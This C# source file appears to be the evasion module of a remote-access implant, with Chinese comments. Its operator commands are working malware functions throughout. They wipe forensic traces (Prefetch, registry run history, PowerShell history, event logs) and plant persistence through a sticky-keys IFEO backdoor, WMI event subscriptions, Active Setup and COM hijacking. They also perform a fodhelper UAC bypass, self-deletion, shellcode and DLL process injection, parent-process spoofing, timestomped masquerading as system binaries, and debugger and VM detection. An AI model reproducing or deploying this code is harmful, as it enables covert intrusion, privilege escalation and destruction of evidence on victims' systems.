using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace Yj
{
    public static partial class EvasionDeep
    {
        public static byte[][] Xp(Transport tr)
        {
            // 会话密钥就是 SecureChannel 的 TxKey/RxKey，内存扫描器
            // （BeaconEye / Hunt-Sleeping-Beacons）正是靠这两段密钥的高熵特征
            // 来定位加密 C2 的。休眠期间把它们加密，扫描器在内存里就找不到
            // 「可解密的密钥」这个锚点。
            //
            // 返回登记进去的那两个数组引用，供调用方在下次重连时交给 Xd() 精确
            // 注销。光靠引用比对删除，必须在还持有原引用的地方做，Transport
            // 一换就找不回来了。
            try
            {
                if (tr == null || tr.Channel == null) return new byte[0][];
                var tx = tr.Channel.TxKey;
                var rx = tr.Channel.RxKey;
                var list = new List<byte[]>(2);
                if (tx != null) { Xm(tx); list.Add(tx); }
                if (rx != null) { Xm(rx); list.Add(rx); }
                return list.ToArray();
            }
            catch (Exception) { return new byte[0][]; }
        }

        // ==================================================== 痕迹清理 ==
        /// <summary>
        /// 清掉本机留下的执行痕迹。逐项可选，默认 all。
        /// 顺序有讲究：先清操作痕迹（最近文档/运行记录），再清系统痕迹
        /// （Prefetch/事件日志）。后者清完动静大，放最后，且失败也不影响前面
        /// 已完成的清理。
        /// </summary>
        public static void Xb(string cwd, Dictionary<string, object> args,
                                    Executor.EmitFn emit)
        {
            string target = Xs(args, "target", "all").ToLowerInvariant();
            bool all = target == "all";
            var log = new List<string>();
            int total = 0;

            // ---- Prefetch：执行过的程序名与时间，取证第一站（需管理员）----
            if (all || target == "prefetch")
            {
                int n = 0;
                try
                {
                    string dir = Xu(Evasion.K01);
                    if (Directory.Exists(dir))
                    {
                        foreach (string f in Directory.GetFiles(dir, "*.pf"))
                        {
                            try { File.Delete(f); n++; } catch (Exception) { }
                        }
                    }
                    log.Add("Prefetch 已删 " + n + " 个 .pf" + (n == 0 ? "（需管理员）" : ""));
                }
                catch (Exception ex) { log.Add("Prefetch: " + ex.Message); }
                total += n;
            }

            // ---- UserAssist：资源管理器记录的 GUI 程序启动次数（ROT13 编码）----
            if (all || target == "userassist")
            {
                int n = 0;
                try
                {
                    string baseKey = @"Software\Microsoft\Windows\CurrentVersion\Explorer\" + Xu(Evasion.K03);
                    using (var k = Registry.CurrentUser.OpenSubKey(baseKey, true))
                    {
                        if (k != null)
                        {
                            foreach (string sub in k.GetSubKeyNames())
                            {
                                try
                                {
                                    k.DeleteSubKeyTree(sub, false);
                                    n++;
                                }
                                catch (Exception) { }
                            }
                        }
                    }
                    log.Add("UserAssist 已删 " + n + " 个 GUID 分支");
                }
                catch (Exception ex) { log.Add("UserAssist: " + ex.Message); }
                total += n;
            }

            // ---- RunMRU：Win+R 历史 ----
            if (all || target == "runmru")
            {
                try
                {
                    using (var k = Registry.CurrentUser.OpenSubKey(
                        @"Software\Microsoft\Windows\CurrentVersion\Explorer\" + Xu(Evasion.K04), true))
                    {
                        if (k != null)
                        {
                            foreach (string v in k.GetValueNames())
                            {
                                if (v == "MRUList") continue;
                                try { k.DeleteValue(v, false); } catch (Exception) { }
                            }
                            k.SetValue("MRUList", "");
                            log.Add("RunMRU 已清空");
                        }
                    }
                }
                catch (Exception ex) { log.Add("RunMRU: " + ex.Message); }
            }

            // ---- 最近访问文档：.lnk 里存着完整原始路径 ----
            if (all || target == "recent")
            {
                int n = 0;
                try
                {
                    string dir = Path.Combine(
                        Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                        Xu(Evasion.K15));
                    if (Directory.Exists(dir))
                    {
                        foreach (string f in Directory.GetFiles(dir))
                        {
                            try { File.Delete(f); n++; } catch (Exception) { }
                        }
                    }
                    log.Add("Recent 已删 " + n + " 个文件");
                }
                catch (Exception ex) { log.Add("Recent: " + ex.Message); }
                total += n;
            }

            // ---- PowerShell 历史：操作员如果在本机跑过命令，全文都在这里 ----
            if (all || target == "pshistory")
            {
                try
                {
                    string p = Path.Combine(
                        Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                        @"Microsoft\Windows\PowerShell\PSReadline\" + Xu(Evasion.K16));
                    if (File.Exists(p))
                    {
                        File.WriteAllText(p, "");
                        log.Add("PowerShell 历史已清空");
                        total++;
                    }
                    else log.Add("PowerShell 历史: 无");
                }
                catch (Exception ex) { log.Add("PowerShell 历史: " + ex.Message); }
            }

            // ---- 事件日志：最后做，动静最大 ----
            if (all || target == "eventlog")
            {
                if (!Evasion.IsElv())
                    log.Add("事件日志: 跳过（需管理员）");
                else
                {
                    var ok = new List<string>();
                    foreach (string ch in Xv(Evasion.K21))
                    {
                        if (ch.Length == 0) continue;
                        try
                        {
                            Util.RunCapture(Xu(Evasion.K14), "cl " + ch, 15000);
                            ok.Add(ch);
                        }
                        catch (Exception) { }
                    }
                    log.Add("事件日志已清: " + string.Join(", ", ok.ToArray()));
                    total += ok.Count;
                }
            }

            Xq(emit, "===== 痕迹清理 (" + target + ") =====\n" +
                      string.Join("\n", log.ToArray()) +
                      "\n--------------------------------------------------\n" +
                      "合计清理 " + total + " 项\n" +
                      "注意：MFT / USN Journal / 卷影副本 不在清理范围，需另行处理\n");
        }

        // ============================================ 后门式持久化 ==
        /// <summary>
        /// IFEO 后门：把 sethc.exe（连按 5 次 Shift）等辅助功能的调试器改成
        /// 我们的载荷。登录界面按 5 次 Shift 就能起 shell，不需要登录、不需要
        /// 桌面，这是最经典的粘滞键后门。
        /// </summary>
        public static void Xc(string cwd, Dictionary<string, object> args,
                                     Executor.EmitFn emit)
        {
            if (!Evasion.IsElv())
            {
                Xr(emit, "需要管理员权限：IFEO 键在 HKLM 下");
                return;
            }
            string action = Xs(args, "action", "add").ToLowerInvariant();
            string which = Xs(args, "key", "all").ToLowerInvariant();
            string exe = Xs(args, "exe", "self").ToLowerInvariant();

            // 用 Executor.Self() 而不是 Util.SelfPath()：AutoOps 的 pebmask 段
            // 已经把 PEB 的 ImagePathName 改成 svchost.exe，SelfPath() 会读到假路径，
            // 写进 IFEO 的 Debugger 就成了「劫持粘滞键去启动 svchost」
            // 既没效果，还会把系统服务卷进来。Self() 命中伪装前的缓存。
            string payload = exe == "cmd" ? Xu(Evasion.K29) : Executor.Self();
            if (payload.Length == 0) payload = Util.SelfPath();
            var targets = new List<string>();
            if (which == "all")
            {
                targets.Add(Xu(Evasion.K05));
                targets.Add(Xu(Evasion.K41));
                targets.Add(Xu(Evasion.K06));
                targets.Add(Xu(Evasion.K42));
                targets.Add(Xu(Evasion.K43));
                targets.Add(Xu(Evasion.K44));
            }
            else if (which == "sethc") targets.Add(Xu(Evasion.K05));
            else if (which == "osk") targets.Add(Xu(Evasion.K41));
            else if (which == "utilman") targets.Add(Xu(Evasion.K06));
            else if (which == "magnify") targets.Add(Xu(Evasion.K42));
            else if (which == "narrator") targets.Add(Xu(Evasion.K43));
            else if (which == "displayswitch") targets.Add(Xu(Evasion.K44));
            else { Xr(emit, "未知 key: " + which); return; }

            string ife = @"SOFTWARE\Microsoft\Windows NT\CurrentVersion\" + Xu(Evasion.K08);
            var log = new List<string>();
            foreach (string t in targets)
            {
                string sub = ife + "\\" + t;
                try
                {
                    if (action == "del")
                    {
                        using (var k = Registry.LocalMachine.OpenSubKey(sub, true))
                        {
                            if (k != null)
                            {
                                k.DeleteValue(Xu(Evasion.K18), false);
                                log.Add("已移除 " + t);
                            }
                            else log.Add("无此键 " + t);
                        }
                    }
                    else
                    {
                        using (var k = Registry.LocalMachine.CreateSubKey(sub))
                        {
                            if (k == null) { log.Add("无法创建 " + sub); continue; }
                            k.SetValue(Xu(Evasion.K18), payload);
                            log.Add("已劫持 " + t + " -> " + payload);
                        }
                    }
                }
                catch (Exception ex) { log.Add(t + ": " + ex.Message); }
            }
            Xq(emit, "===== IFEO 辅助功能后门 (" + action + ") =====\n" +
                      string.Join("\n", log.ToArray()) +
                      "\n--------------------------------------------------\n" +
                      "触发方式：登录界面连按 5 次 Shift / 点「轻松使用」图标\n" +
                      "清除方式：sticky action=del\n");
        }

        /// <summary>
        /// WMI 永久事件订阅：三种对象（Filter / Consumer / Binding）注册在
        /// root\subscription 里，由 WMI 服务在指定事件发生时主动拉起载荷。
        /// 优势：不写文件、不建服务、不出现在启动项里，常规排查看不到。
        /// 劣势：需要管理员，且 WMI 仓库体积会略增。
        /// </summary>
        public static void Xd(string cwd, Dictionary<string, object> args,
                                  Executor.EmitFn emit)
        {
            if (!Evasion.IsElv())
            {
                Xr(emit, "需要管理员权限：root\\subscription 命名空间写入要求提升");
                return;
            }
            string action = Xs(args, "action", "add").ToLowerInvariant();
            string name = Xs(args, "name", "YjUpdate");
            string payload = Xs(args, "cmd", "");
            if (payload.Length == 0) payload = Util.SelfPath();

            // 用临时 .ps1 而不是 -Command：省掉几层引号转义，可读性也更好
            var ps = new StringBuilder();
            if (action == "del")
            {
                ps.AppendLine("$ErrorActionPreference='SilentlyContinue'");
                ps.AppendLine("Get-WmiObject -Namespace root\\subscription -Class __FilterToConsumerBinding |");
                ps.AppendLine("  Where-Object { $_.Filter.Name -eq '" + name + "' } | Remove-WmiObject");
                ps.AppendLine("Get-WmiObject -Namespace root\\subscription -Class __EventFilter |");
                ps.AppendLine("  Where-Object { $_.Name -eq '" + name + "' } | Remove-WmiObject");
                ps.AppendLine("Get-WmiObject -Namespace root\\subscription -Class CommandLineEventConsumer |");
                ps.AppendLine("  Where-Object { $_.Name -eq '" + name + "' } | Remove-WmiObject");
                ps.AppendLine("Write-Output 'removed'");
            }
            else
            {
                // 触发器：每 5 分钟一次的系统性能事件，最不显眼
                string query = "SELECT * FROM __InstanceModificationEvent WITHIN 300 " +
                               "WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'";
                ps.AppendLine("$ErrorActionPreference='Stop'");
                ps.AppendLine("$n='" + name + "'");
                ps.AppendLine("$q=\"" + query + "\"");
                ps.AppendLine("$p='" + payload.Replace("'", "''") + "'");
                ps.AppendLine("Get-WmiObject -Namespace root\\subscription -Class __EventFilter |");
                ps.AppendLine("  Where-Object { $_.Name -eq $n } | Remove-WmiObject");
                ps.AppendLine("$f = Set-WmiInstance -Namespace root\\subscription -Class __EventFilter -Arguments @{");
                ps.AppendLine("  Name=$n; EventNamespace='root\\cimv2'; QueryLanguage='WQL'; Query=$q }");
                ps.AppendLine("$c = Set-WmiInstance -Namespace root\\subscription -Class CommandLineEventConsumer -Arguments @{");
                ps.AppendLine("  Name=$n; CommandLineTemplate=$p; RunInteractively=$false }");
                ps.AppendLine("Set-WmiInstance -Namespace root\\subscription -Class __FilterToConsumerBinding -Arguments @{");
                ps.AppendLine("  Filter=$f; Consumer=$c }");
                ps.AppendLine("Write-Output 'installed'");
            }

            string tmp = Path.Combine(Path.GetTempPath(), "yj_" + Guid.NewGuid().ToString("N") + ".ps1");
            try
            {
                File.WriteAllText(tmp, ps.ToString(), Encoding.UTF8);
                string outp = Util.RunCapture(Xu(Evasion.K16),
                    "-NoProfile -NonInteractive -ExecutionPolicy Bypass -File \"" + tmp + "\"",
                    60000);
                Xq(emit, "===== WMI 永久事件订阅 (" + action + ") =====\n" +
                          outp.Trim() + "\n");
            }
            catch (Exception ex) { Xr(emit, "WMI 操作失败: " + ex.Message); }
            finally { try { File.Delete(tmp); } catch (Exception) { } }
        }

        /// <summary>
        /// Active Setup：HKLM 下登记一个组件，值 Version 与 HKCU 下同名组件不
        /// 一致时，用户每次登录 explorer 都会执行 StubPath。
        /// 特点：不依赖 Run 键、不出现在 msconfig、普通用户无法删除 HKLM 部分。
        /// </summary>
        public static void Xe(string cwd, Dictionary<string, object> args,
                                     Executor.EmitFn emit)
        {
            if (!Evasion.IsElv())
            {
                Xr(emit, "需要管理员权限：Active Setup 在 HKLM 下");
                return;
            }
            string action = Xs(args, "action", "add").ToLowerInvariant();
            string guid = Xs(args, "guid", "{B5F8350B-0548-48B1-A6EE-88BD00B4A5E7}");
            string payload = Xs(args, "cmd", "");
            // Self() 优先：pebmask 之后 Util.SelfPath() 会返回伪装出来的
            // svchost.exe 路径，写进 Active Setup 就完全指错了对象。
            if (payload.Length == 0) payload = Executor.Self();
            if (payload.Length == 0) payload = Util.SelfPath();

            string hklm = @"SOFTWARE\Microsoft\Active Setup\Installed Components\" + guid;
            string hkcu = @"Software\Microsoft\Active Setup\Installed Components\" + guid;
            var log = new List<string>();
            try
            {
                if (action == "del")
                {
                    try { Registry.LocalMachine.DeleteSubKeyTree(hklm, false); log.Add("HKLM 已删"); }
                    catch (Exception) { }
                    try { Registry.CurrentUser.DeleteSubKeyTree(hkcu, false); log.Add("HKCU 已删"); }
                    catch (Exception) { }
                }
                else
                {
                    using (var k = Registry.LocalMachine.CreateSubKey(hklm))
                    {
                        k.SetValue(null, "Windows 组件更新");
                        k.SetValue("StubPath", payload);
                        k.SetValue("Version", "1,0,0,0");
                        k.SetValue("IsInstalled", 0, RegistryValueKind.DWord);
                        log.Add("HKLM 已写入 " + guid);
                    }
                    // 确保 HKCU 侧没有同名项，有的话就不再触发
                    try { Registry.CurrentUser.DeleteSubKeyTree(hkcu, false); log.Add("HKCU 侧已清空（保证触发）"); }
                    catch (Exception) { }
                    log.Add("StubPath = " + payload);
                }
            }
            catch (Exception ex) { log.Add("失败: " + ex.Message); }
            Xq(emit, "===== Active Setup 持久化 (" + action + ") =====\n" +
                      string.Join("\n", log.ToArray()) +
                      "\n--------------------------------------------------\n" +
                      "触发时机：下次任意用户登录后 explorer 初始化时\n");
        }

        // ================================================== UAC 绕过 ==
        /// <summary>
        /// fodhelper UAC 绕过（Win10 全版本有效）。
        /// fodhelper.exe 是 autoElevate 的微软签名程序，它在读
        /// HKCU\Software\Classes\ms-settings\shell\open\command 时不校验 HKCU
        /// 归属，于是普通用户写这个键就能让它以高完整性执行任意命令，全程无
        /// 弹窗。
        /// </summary>
        public static void Xf(string cwd, Dictionary<string, object> args,
                                  Executor.EmitFn emit)
        {
            string action = Xs(args, "action", "add").ToLowerInvariant();
            string payload = Xs(args, "cmd", "");
            if (payload.Length == 0) payload = Executor.Self();
            if (payload.Length == 0) payload = Util.SelfPath();
            string key = Xu(Evasion.K27);
            var log = new List<string>();
            try
            {
                if (action == "del")
                {
                    try
                    {
                        Registry.CurrentUser.DeleteSubKeyTree(
                            @"Software\Classes\ms-settings", false);
                        log.Add("已删除 HKCU\\Software\\Classes\\ms-settings");
                    }
                    catch (Exception ex) { log.Add("删除失败: " + ex.Message); }
                }
                else
                {
                    using (var k = Registry.CurrentUser.CreateSubKey(key))
                    {
                        k.SetValue(null, payload);
                        k.SetValue(Xu(Evasion.K34), "");
                        log.Add("已写入 " + key);
                        log.Add("  (Default) = " + payload);
                        log.Add("  DelegateExecute = \"\"");
                    }
                    // 启动 fodhelper：它会以 high integrity 拉起上面的命令
                    try
                    {
                        var psi = new ProcessStartInfo(Xu(Evasion.K27));
                        psi.UseShellExecute = false;
                        psi.CreateNoWindow = true;
                        Process.Start(psi);
                        log.Add("已启动 fodhelper.exe，等待其拉起高权限进程");
                    }
                    catch (Exception ex) { log.Add("启动 fodhelper 失败: " + ex.Message); }
                }
            }
            catch (Exception ex) { log.Add("失败: " + ex.Message); }
            Xq(emit, "===== fodhelper UAC 绕过 (" + action + ") =====\n" +
                      string.Join("\n", log.ToArray()) +
                      "\n--------------------------------------------------\n" +
                      "生效前提：当前进程完整性为 Medium（普通用户）\n" +
                      "清理：fod action=del\n");
        }

        /// <summary>
        /// COM 劫持：在 HKCU\Software\Classes\CLSID 下伪造一个 COM 类，指定
        /// InprocServer32 指向我们的 DLL。当系统/第三方程序按 CLSID 加载该组件
        /// 时，HKCU 优先级高于 HKLM，加载的就是我们的。常用于劫持「登录时必被
        /// 加载」的 Shell 扩展类。
        /// </summary>
        public static void Xg(string cwd, Dictionary<string, object> args,
                                     Executor.EmitFn emit)
        {
            string action = Xs(args, "action", "add").ToLowerInvariant();
            string clsid = Xs(args, "clsid", "{b5f8350b-0548-48b1-a6ee-88bd00b4a5e7}");
            string dll = Xs(args, "dll", "");
            if (!clsid.StartsWith("{")) clsid = "{" + clsid + "}";
            var log = new List<string>();
            string baseKey = @"Software\Classes\CLSID\" + clsid;
            try
            {
                if (action == "del")
                {
                    try
                    {
                        Registry.CurrentUser.DeleteSubKeyTree(baseKey, false);
                        log.Add("已删除 HKCU\\" + baseKey);
                    }
                    catch (Exception ex) { log.Add("删除失败: " + ex.Message); }
                }
                else
                {
                    if (dll.Length == 0)
                    {
                        Xr(emit, "缺少 dll= 参数（要劫持到的 DLL 完整路径）");
                        return;
                    }
                    if (!File.Exists(dll))
                    {
                        Xr(emit, "DLL 不存在: " + dll);
                        return;
                    }
                    using (var k = Registry.CurrentUser.CreateSubKey(baseKey + @"\InprocServer32"))
                    {
                        k.SetValue(null, dll);
                        k.SetValue("ThreadingModel", "Both");
                        log.Add("已写入 HKCU\\" + baseKey + "\\InprocServer32");
                        log.Add("  (Default) = " + dll);
                    }
                }
            }
            catch (Exception ex) { log.Add("失败: " + ex.Message); }
            Xq(emit, "===== COM 劫持 (" + action + ") =====\n" +
                      string.Join("\n", log.ToArray()) + "\n");
        }

        // ==================================================== 自删除 ==
        /// <summary>
        /// 自删除：把当前 exe 复制到临时目录，启动一个脱离父进程的 cmd，由它
        /// 在几秒后删除原文件，然后本进程退出。
        /// 之所以要复制：Windows 上运行中的 exe 文件被独占，不能直接删自己，
        /// 必须先让「另一个文件里的自己」活着。
        /// </summary>
        public static void Xh(string cwd, Dictionary<string, object> args,
                                      Executor.EmitFn emit)
        {
            string self = Executor.Self();
            if (self.Length == 0) self = Util.SelfPath();
            string delay = Xs(args, "delay", "3");
            try
            {
                string tmp = Path.Combine(Path.GetTempPath(),
                    Path.GetFileNameWithoutExtension(self) + "_" +
                    Guid.NewGuid().ToString("N").Substring(0, 6) + ".exe");
                File.Copy(self, tmp, true);
                string line = "/c ping 127.0.0.1 -n " + delay + " >nul & " +
                              "del /f /q \"" + self + "\" & " +
                              "del /f /q \"" + tmp + "\"";
                var psi = new ProcessStartInfo(Xu(Evasion.K29), line);
                psi.UseShellExecute = false;
                psi.CreateNoWindow = true;
                psi.WindowStyle = ProcessWindowStyle.Hidden;
                Process.Start(psi);
                Xq(emit, "自删除已排程\n  原文件: " + self +
                          "\n  中转:   " + tmp +
                          "\n  延迟:   " + delay + " 秒后删除\n  本进程即将退出");
                Thread.Sleep(300);
                Environment.Exit(0);
            }
            catch (Exception ex) { Xr(emit, "自删除失败: " + ex.Message); }
        }

        // ==================================================== 进程注入 ==
        /// <summary>
        /// 跨进程注入。两种载荷：
        ///   dll=<路径>  → CreateRemoteThread + LoadLibraryA，最稳
        ///   sc=<base64> → 直接把 shellcode 写进目标进程并建线程执行
        /// 用 OpenProcess 而非调试权限，普通用户对同权限进程即可注入。
        /// </summary>
        public static void Xi(string cwd, Dictionary<string, object> args,
                                     Executor.EmitFn emit)
        {
            int pid = Xt(args, "pid", 0);
            string dll = Xs(args, "dll", "");
            string sc = Xs(args, "sc", "");
            if (pid <= 0) { Xr(emit, "缺少 pid= 参数"); return; }
            if (dll.Length == 0 && sc.Length == 0)
            {
                Xr(emit, "需要 dll=<路径> 或 sc=<base64 shellcode> 之一");
                return;
            }

            // PROCESS_CREATE_THREAD|QUERY_INFORMATION|VM_OPERATION|VM_WRITE|VM_READ
            const uint ACCESS = 0x0002 | 0x0400 | 0x0008 | 0x0020 | 0x0010;
            IntPtr hp = IntPtr.Zero;
            try
            {
                hp = OpenProcess(ACCESS, false, pid);
                if (hp == IntPtr.Zero)
                {
                    Xr(emit, "OpenProcess 失败 (err " + Marshal.GetLastWin32Error() +
                              ")：目标进程权限高于本进程，或已退出");
                    return;
                }

                byte[] payload;
                IntPtr start;
                if (dll.Length > 0)
                {
                    if (!File.Exists(dll)) { Xr(emit, "DLL 不存在: " + dll); return; }
                    payload = Encoding.ASCII.GetBytes(dll + "\0");
                    // LoadLibraryA 在目标进程里的地址（kernel32 在每个进程里基址相同）
                    IntPtr k32 = GetModuleHandleA(Xu(Evasion.K57));
                    start = GetProcAddress(k32, "LoadLibraryA");
                    if (start == IntPtr.Zero) { Xr(emit, "找不到 LoadLibraryA"); return; }
                }
                else
                {
                    try { payload = Convert.FromBase64String(sc); }
                    catch (Exception) { Xr(emit, "shellcode base64 解码失败"); return; }
                    start = IntPtr.Zero;   // 后面写为缓冲区首地址
                }

                // MEM_COMMIT|MEM_RESERVE = 0x3000, PAGE_EXECUTE_READWRITE = 0x40
                IntPtr mem = VirtualAllocEx(hp, IntPtr.Zero, (UIntPtr)payload.Length,
                                            0x3000, 0x40);
                if (mem == IntPtr.Zero)
                {
                    Xr(emit, "VirtualAllocEx 失败 (err " + Marshal.GetLastWin32Error() + ")");
                    return;
                }
                UIntPtr written;
                if (!WriteProcessMemory(hp, mem, payload, (UIntPtr)payload.Length, out written))
                {
                    Xr(emit, "WriteProcessMemory 失败 (err " + Marshal.GetLastWin32Error() + ")");
                    return;
                }
                if (start == IntPtr.Zero) start = mem;

                uint tid;
                IntPtr th = CreateRemoteThread(hp, IntPtr.Zero, UIntPtr.Zero,
                                               start, mem, 0, out tid);
                if (th == IntPtr.Zero)
                {
                    Xr(emit, "CreateRemoteThread 失败 (err " + Marshal.GetLastWin32Error() +
                              ")：目标可能是 32 位而本进程 64 位");
                    return;
                }
                WaitForSingleObject(th, 5000);
                uint code;
                GetExitCodeThread(th, out code);
                CloseHandle(th);

                string kind = dll.Length > 0 ? ("DLL " + dll) : ("shellcode " + payload.Length + " 字节");
                Xq(emit, "===== 进程注入 =====\n" +
                          "目标 PID : " + pid + "\n" +
                          "载荷     : " + kind + "\n" +
                          "远程内存 : 0x" + mem.ToInt64().ToString("X") + "\n" +
                          "线程 ID  : " + tid + "\n" +
                          "退出码   : " + code + "\n");
            }
            catch (Exception ex) { Xr(emit, "注入异常: " + ex.Message); }
            finally { try { if (hp != IntPtr.Zero) CloseHandle(hp); } catch (Exception) { } }
        }

        // ============================================ 父进程伪造 ==
        /// <summary>
        /// PPID spoofing：CreateProcessW 时用 PROC_THREAD_ATTRIBUTE_PARENT_PROCESS
        /// 指定假爹。子进程的父 PID 会写成 explorer.exe / svchost.exe，进程树
        /// 里看不出它是我们拉起来的，专门对付「父进程是可疑程序 → 判定恶意」
        /// 这条启发式。
        /// </summary>
        public static void Xj(string cwd, Dictionary<string, object> args,
                                   Executor.EmitFn emit)
        {
            string exe = Xs(args, "exe", "");
            string extra = Xs(args, "args", "");
            string parentName = Xs(args, "parent", Xu(Evasion.K13));
            if (exe.Length == 0) exe = Executor.Self();
            if (exe.Length == 0) exe = Util.SelfPath();

            IntPtr hParent = IntPtr.Zero;
            try
            {
                int ppid = 0;
                foreach (var p in Process.GetProcessesByName(
                             Path.GetFileNameWithoutExtension(parentName)))
                {
                    try { ppid = p.Id; p.Dispose(); break; }
                    catch (Exception) { }
                }
                if (ppid == 0) { Xr(emit, "找不到父进程模板: " + parentName); return; }

                const uint PACCESS = 0x0002 | 0x0400 | 0x0008 | 0x0010;  // CREATE_THREAD|QUERY|VM_OP|VM_WRITE
                hParent = OpenProcess(PACCESS, false, ppid);
                if (hParent == IntPtr.Zero)
                {
                    Xr(emit, "无法打开 " + parentName + " (pid " + ppid +
                              ") err " + Marshal.GetLastWin32Error());
                    return;
                }

                IntPtr size = IntPtr.Zero;
                InitializeProcThreadAttributeList(IntPtr.Zero, 1, 0, ref size);
                IntPtr list = Marshal.AllocHGlobal(size);
                try
                {
                    if (!InitializeProcThreadAttributeList(list, 1, 0, ref size))
                    {
                        Xr(emit, "初始化属性列表失败");
                        return;
                    }
                    // PROC_THREAD_ATTRIBUTE_PARENT_PROCESS = 0x00020000
                    if (!UpdateProcThreadAttribute(list, 0, (IntPtr)0x00020000,
                                                   ref hParent, (UIntPtr)IntPtr.Size,
                                                   IntPtr.Zero, IntPtr.Zero))
                    {
                        Xr(emit, "设置父进程属性失败 (err " + Marshal.GetLastWin32Error() + ")");
                        return;
                    }

                    var si = new SIEX();
                    si.StartupInfo.cb = Marshal.SizeOf(typeof(SIEX));
                    si.lpAttributeList = list;
                    PI pi;
                    string cmdline = "\"" + exe + "\"";
                    if (extra.Length > 0) cmdline += " " + extra;

                    // EXTENDED_STARTUPINFO_PRESENT = 0x00080000, CREATE_NEW_CONSOLE = 0x10
                    bool ok = CreateProcessW(null, cmdline, IntPtr.Zero, IntPtr.Zero,
                                             false, 0x00080000 | 0x00000010,
                                             IntPtr.Zero, null, ref si, out pi);
                    if (!ok)
                    {
                        Xr(emit, "CreateProcess 失败 (err " + Marshal.GetLastWin32Error() + ")");
                        return;
                    }
                    Xq(emit, "===== 父进程伪造 =====\n" +
                              "新进程 PID : " + pi.dwProcessId + "\n" +
                              "命令行     : " + cmdline + "\n" +
                              "伪装父进程 : " + parentName + " (pid " + ppid + ")\n" +
                              "效果：任务管理器「父进程」列显示为 " + parentName + "\n");
                    CloseHandle(pi.hProcess);
                    CloseHandle(pi.hThread);
                }
                finally
                {
                    try { DeleteProcThreadAttributeList(list); } catch (Exception) { }
                    try { Marshal.FreeHGlobal(list); } catch (Exception) { }
                }
            }
            catch (Exception ex) { Xr(emit, "异常: " + ex.Message); }
            finally { try { if (hParent != IntPtr.Zero) CloseHandle(hParent); } catch (Exception) { } }
        }

        // ============================================ 伪装与时间戳 ==
        /// <summary>
        /// 进程伪装：换一个像系统组件的文件名落到隐蔽目录，并把三处时间戳
        /// （创建/访问/修改）改成与 svchost.exe 一致，分析员按时间排序找「最近
        /// 落地的可疑文件」时会被骗过去。
        /// </summary>
        public static void Xk(string cwd, Dictionary<string, object> args,
                                   Executor.EmitFn emit)
        {
            string name = Xs(args, "name", "");
            string dir = Xs(args, "dir", "");
            if (dir.Length == 0)
                dir = Path.Combine(Environment.GetFolderPath(
                    Environment.SpecialFolder.LocalApplicationData), "Microsoft\\Windows\\Caches");
            if (name.Length == 0)
            {
                string[] pool = { "fontdrvhost.exe", "RuntimeBroker.exe",
                                  "dllhost.exe", "sihost.exe", "ctfmon.exe" };
                name = pool[new Random().Next(pool.Length)];
            }
            try
            {
                Directory.CreateDirectory(dir);
                string dst = Path.Combine(dir, name);
                // 必须用 Executor.Self() 而不是 Util.SelfPath()：AutoOps 的
                // pebmask 段会把 PEB 里的 ImagePathName 改成
                // C:\WINDOWS\system32\svchost.exe，之后 SelfPath() 走
                // Process.MainModule.FileName 拿到的就是那个假路径，复制过去
                // 等于把 svchost.exe 拷了一份，既没用又极显眼。
                // Self() 命中缓存，返回的是伪装前的真实路径。
                string src = Executor.Self();
                if (src.Length == 0) src = Util.SelfPath();
                File.Copy(src, dst, true);
                Executor.MarkLanded(dst);   // 登记台账，自毁时靠它删

                // 时间戳对齐 svchost.exe
                long c = 0, a = 0, w = 0;
                try
                {
                    string refFile = Path.Combine(
                        Environment.GetFolderPath(Environment.SpecialFolder.System),
                        Xu(Evasion.K54));
                    if (File.Exists(refFile))
                    {
                        c = File.GetCreationTimeUtc(refFile).ToFileTimeUtc();
                        a = File.GetLastAccessTimeUtc(refFile).ToFileTimeUtc();
                        w = File.GetLastWriteTimeUtc(refFile).ToFileTimeUtc();
                        File.SetCreationTimeUtc(dst, File.GetCreationTimeUtc(refFile));
                        File.SetLastAccessTimeUtc(dst, File.GetLastAccessTimeUtc(refFile));
                        File.SetLastWriteTimeUtc(dst, File.GetLastWriteTimeUtc(refFile));
                    }
                }
                catch (Exception) { }

                try { File.SetAttributes(dst, FileAttributes.Hidden | FileAttributes.System); }
                catch (Exception) { }

                Xq(emit, "===== 进程伪装 =====\n" +
                          "落地路径 : " + dst + "\n" +
                          "时间戳   : " + (w > 0 ? "已对齐 svchost.exe" : "对齐失败（跳过）") + "\n" +
                          "属性     : Hidden + System\n");
            }
            catch (Exception ex) { Xr(emit, "伪装失败: " + ex.Message); }
        }

        // ================================================== 操作员命令 ==
        public static void X6(string cwd, Dictionary<string, object> args,
                                   Executor.EmitFn emit)
        {
            int sec = Xt(args, "seconds", 60);
            Xq(emit, "===== sleep mask =====\n" + Xl(sec) + "\n");
        }

        public static void X7(string cwd, Dictionary<string, object> args,
                                 Executor.EmitFn emit)
        {
            var sb = new StringBuilder();
            sb.AppendLine("===== CPUID / 虚拟化设备检测 =====");
            string hv = null;
            try
            {
                // 用 WMI 兜底 CPUID（.NET 2.0 没有 __cpuid）
                string o = Util.RunCapture(Xu(Evasion.K49),
                    "cpu get Manufacturer,Name,NumberOfCores /format:list", 15000);
                sb.AppendLine("CPU: " + o.Replace("\r\n", " ").Trim());
            }
            catch (Exception) { }
            try
            {
                using (var k = Registry.LocalMachine.OpenSubKey(
                    @"HARDWARE\DESCRIPTION\System\CentralProcessor\0"))
                {
                    if (k != null)
                    {
                        string id = k.GetValue("ProcessorNameString") as string;
                        if (id != null) sb.AppendLine("型号: " + id.Trim());
                    }
                }
            }
            catch (Exception) { }
            try { hv = X4(); } catch (Exception) { }
            sb.AppendLine("虚拟化设备: " + (hv == null ? "未发现" : "★ " + hv));
            string w = X3();
            sb.AppendLine("调试器窗口: " + (w == null ? "未发现" : "★ " + w));
            string b = X2();
            sb.AppendLine("硬件断点  : " + (b == null ? "无" : "★ " + b));
            Xq(emit, sb.ToString());
        }

        public static void X8(string cwd, Dictionary<string, object> args,
                                   Executor.EmitFn emit)
        {
            string s = X2();
            Xq(emit, "===== 硬件断点检测 =====\n" +
                      (s == null ? "DR0~DR3 均为 0，无硬件断点" : "★ " + s) + "\n");
        }

        public static void X9(string cwd, Dictionary<string, object> args,
                                   Executor.EmitFn emit)
        {
            string s = X3();
            Xq(emit, "===== 调试器窗口枚举 =====\n" +
                      (s == null ? "未发现调试器特征窗口" : "★ " + s) + "\n");
        }

